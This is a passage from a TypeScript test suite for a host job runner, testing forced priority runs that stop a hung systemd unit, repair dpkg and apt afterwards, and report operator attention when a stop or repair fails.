      expect(run(["start"], request(forced({}, { steps: [{ name: "one", run: holdForce, timeoutSeconds: 30 }] }), approved, "job-2"), { STUB_SYSTEMD_RUN_DETACH: "1" }).code).toBe(0);
      expect(await waitFor(() => existsSync(path.join(dir, "step-one")))).toBe(true);
      expect(readRun("job-2").force).toMatchObject({ reason: "beb2bcd3 hängt seit 30.12. 13:08", stops: null, beside: ["job-1"], stop: null });
      // Beside an active force run: neither a normal run nor a second force run.
      const second = run(["start"], request(forced({}), approved, "job-4"));
      expect(second.code).toBe(75);
      expect(second.stderr).toMatch(/another host run is active: job-[12]/);
      expect(run(["start"], request(manifest(), {}, "job-5")).code).toBe(75);
      expect(existsSync(path.join(dir, "runs", "job-4"))).toBe(false);
      expect(existsSync(path.join(dir, "runs", "job-5"))).toBe(false);
      rmSync(path.join(dir, "hold-job-2"));
      expect(await waitFor(() => readRun("job-2").phase === "finished")).toBe(true);
      expect(readRun("job-2").status).toBe("success");
      expect(readFileSync(path.join(dir, "runs", "job-2", "output.log"), "utf8")).toContain("== force: priority run beside job-1 (operator approved)");
      expect(orderLog()).not.toContain("systemctl stop");
    } finally { release(); rmSync(path.join(dir, "hold-job-2"), { force: true }); }
  }, 40_000);

  it("stops exactly cockpit-host-run-<stops>, waits for its confirmed end, reports it and repairs dpkg after a mutating run", async () => {
    const release = await startHanging(HUNG);
    try {
      writeFileSync(path.join(dir, "dpkg-dirty"), "");
      // A gap between the reads: the killed payload stays a zombie until it is reaped.
      const out = run(["start"], request(forced({ stops: HUNG }), approved, "job-2"), { HOST_RUN_UNIT_END_GAP_MS: "100" });
      expect(out.code).toBe(0);
      const state = readRun("job-2");
      expect(state.force.stop).toMatchObject({ job: HUNG, unit: `cockpit-host-run-${HUNG}`, result: "stopped", systemctl: 0 });
      const order = orderLog();
      expect(order).toContain(`systemctl stop cockpit-host-run-${HUNG}`);
      expect(order.match(/systemctl stop/g)).toHaveLength(1);
      // The repair of a failed package step runs once after the stop (dpkg --audit dirty).
      expect(order.indexOf("dpkg --configure")).toBeGreaterThan(order.indexOf("systemctl stop"));
      expect(state.repair).toMatchObject({ why: `the forced stop of ${HUNG}` });
      expect(state.status).toBe("success");
      const log = readFileSync(path.join(dir, "runs", "job-2", "output.log"), "utf8");
      expect(log).toMatch(new RegExp(`== \\S+ force: stopped ${HUNG} — ${HUNG} ended \\(systemctl stop exit 0; confirmed by 3 reads\\)`));
      expect(log.indexOf("force: stopped")).toBeLessThan(log.indexOf("step 1/2: one"));
      // The stopped run ends through the ordinary status logic as failed; the door is free again.
      expect(status(HUNG).state).toMatchObject({ phase: "finished", status: "failed" });
      expect(run(["start"], request(manifest(), {}, "job-3")).code).toBe(0);
    } finally { release(); }
  }, 40_000);

  // Zweitprüfung PR #158, H1 (card t_8410686e): a repair after the stop that
  // does not end cleanly fails the force run before its own steps and leaves
  // `attention` (operator) in its result, instead of "success".
  for (const [marker, dpkg, apt] of [["dpkg-configure-fail", 1, 0], ["apt-fix-fail", 0, 100]] as const) {
    it(`fails the force run and reports attention when the repair after the stop fails (${marker})`, async () => {
      const release = await startHanging(HUNG);
      try {
        writeFileSync(path.join(dir, "dpkg-dirty"), "");
        writeFileSync(path.join(dir, marker), "");
        const out = run(["start"], request(forced({ stops: HUNG }, { steps: [{ name: "one", run: `touch ${dir}/step-one`, timeoutSeconds: 30 }] }), approved, "job-2"), { HOST_RUN_UNIT_END_GAP_MS: "100" });
        expect(out.code).toBe(0);
        const state = readRun("job-2");
        expect(state.force.stop).toMatchObject({ result: "stopped" });
        expect(state.repair).toMatchObject({ why: `the forced stop of ${HUNG}`, dpkg, apt });
        expect(state).toMatchObject({ phase: "finished", status: "failed" });
        expect(state.error).toContain(`the repair after the forced stop of ${HUNG} did not end cleanly; the run stops before step 1`);
        expect(state.attention).toMatchObject({ level: "operator", step: "repair" });
        expect(state.attention.message).toContain(`(dpkg --configure -a exit ${dpkg}, apt-get -f install exit ${apt}); packages may be half configured — the operator must look at the host`);
        expect(existsSync(path.join(dir, "step-one"))).toBe(false);
        const log = readFileSync(path.join(dir, "runs", "job-2", "output.log"), "utf8");
        expect(log).toContain("OPERATOR: the repair after the forced stop of");
        // The answer of `status` carries it to the API.
        expect(status("job-2").state.attention).toMatchObject({ level: "operator", step: "repair" });
      } finally { release(); }
    }, 40_000);
  }

  // Card t_eefed3cb: a stop without effect (still_active) is an operator
  // attention until the end of the run. A step's overrun covers it only while
  // that step runs; after every step it stands again, also in the result.
  it("keeps attention (operator) for a unit still active after the stop through every step into the result", async () => {
    const release = await startHanging(HUNG);
    try {
      writeFileSync(path.join(dir, "stop-noop"), "");
      writeFileSync(path.join(dir, "dpkg-dirty"), "");
      const during = path.join(dir, "during-overrun.json");
      const steps = [
        { name: "one", run: `touch ${dir}/step-one`, timeoutSeconds: 30 },
        { name: "slow", run: `sleep 2; cp ${statePath("job-2")} ${during}`, timeoutSeconds: 1 },
        { name: "three", run: `touch ${dir}/step-three`, timeoutSeconds: 30 },
      ];
      const out = run(["start"], request(forced({ stops: HUNG }, { steps }), approved, "job-2"), { HOST_RUN_UNIT_END_GAP_MS: "50", HOST_RUN_FORCE_STOP_ROUNDS: "2" });
      expect(out.code).toBe(0);
      const state = readRun("job-2");
      expect(state.force.stop).toMatchObject({ job: HUNG, result: "still_active", systemctl: 0 });
      // The run itself goes on as before (3b): its steps and checks ran, no repair.
      expect(state).toMatchObject({ phase: "finished", status: "success" });
      expect(state.steps.map((step: { status: string }) => step.status)).toEqual(["success", "success", "success"]);
      expect(state.repair).toBeUndefined();
      expect(orderLog()).not.toContain("dpkg --configure");
      const expected = { level: "operator", step: "force-stop", name: `systemctl stop cockpit-host-run-${HUNG}` };
      expect(state.attention).toMatchObject(expected);
      expect(state.attention.message).toBe(`the stopped run ${HUNG} (unit cockpit-host-run-${HUNG}) is still active after systemctl stop and keeps running beside this priority run — the operator must look at the host`);
      // While the slow step overran, its own report stood there.
      expect(JSON.parse(readFileSync(during, "utf8")).attention).toMatchObject({ level: "overrun", step: 2 });
      const log = readFileSync(path.join(dir, "runs", "job-2", "output.log"), "utf8");
      expect(log).toContain(`OPERATOR: the stopped run ${HUNG}`);
      // The answer of `status` carries it to the API; the hanging run is still active.
      expect(status("job-2").state.attention).toMatchObject(expected);
      expect(readRun(HUNG).phase).toBe("running");
    } finally { release(); rmSync(path.join(dir, "stop-noop"), { force: true }); }
  }, 40_000);

  // Zweitprüfung PR #158, B1: a read-only run has no net before it and repairs
  // nothing after it, so it must never end a mutating run mid-way (dpkg).
  it("refuses stops in a read-only run (mutates false) before anything, and the hanging mutating run keeps running", async () => {
    const release = await startHanging(HUNG);
    try {
      writeFileSync(path.join(dir, "dpkg-dirty"), "");
      const out = run(["start"], request(forced({ stops: HUNG }, { mutates: false }), approved, "job-2"), { HOST_RUN_UNIT_END_GAP_MS: "100" });
      expect(out.code).toBe(64);
      expect(out.stderr).toContain("invalid host-run manifest: force stops ends another run and changes the system; mutates must be true");
      expect(existsSync(path.join(dir, "runs", "job-2"))).toBe(false);
      const order = orderLog();
      expect(order).not.toContain("systemctl stop");
      expect(order).not.toContain("dpkg --configure");
      expect(readRun(HUNG).phase).toBe("running");
      // Inside the unit too (a stored request): no stop, no step.
      const jobDir = path.join(dir, "runs", "job-9");
      mkdirSync(jobDir, { recursive: true });
      writeFileSync(path.join(jobDir, "request.json"), request(forced({ stops: HUNG }, { mutates: false }), approved, "job-9"));
      writeFileSync(path.join(jobDir, "state.json"), JSON.stringify({ version: 1, jobId: "job-9", phase: "preflight", status: "running", nextStep: 0, boots: ["boot-a"], steps: [], checks: [] }));
      const inUnit = run(["--payload", "job-9"], "", { COCKPIT_HOST_RUN_IN_UNIT: "1" });
      expect(inUnit.code).toBe(64);
      expect(orderLog()).not.toContain("systemctl stop");
      expect(existsSync(path.join(dir, "step-one"))).toBe(false);
      // A read-only force run without stops still starts beside the active run.
      expect(run(["start"], request(forced({}, { mutates: false }), approved, "job-3")).code).toBe(0);
      expect(readRun("job-3").force).toMatchObject({ stops: null, beside: [HUNG], stop: null });
    } finally { release(); }
  }, 40_000);

  it("stops nothing for a job that is unknown or no longer active, and goes on", () => {
    expect(run(["start"], request(forced({ stops: HUNG }), approved, "job-2")).code).toBe(0);
    expect(readRun("job-2").force.stop).toMatchObject({ job: HUNG, result: "not_found" });
    expect(readRun("job-2").status).toBe("success");
    // A finished run of that id: not active, not stopped.
    expect(run(["start"], request(manifest(), {}, HUNG)).code).toBe(0);
    expect(run(["start"], request(forced({ stops: HUNG }), approved, "job-3")).code).toBe(0);
    expect(readRun("job-3").force.stop).toMatchObject({ result: "not_active" });
    expect(orderLog()).not.toContain("systemctl stop");
    expect(readFileSync(path.join(dir, "runs", "job-3", "output.log"), "utf8")).toContain(`force: not active ${HUNG}`);
  });
});
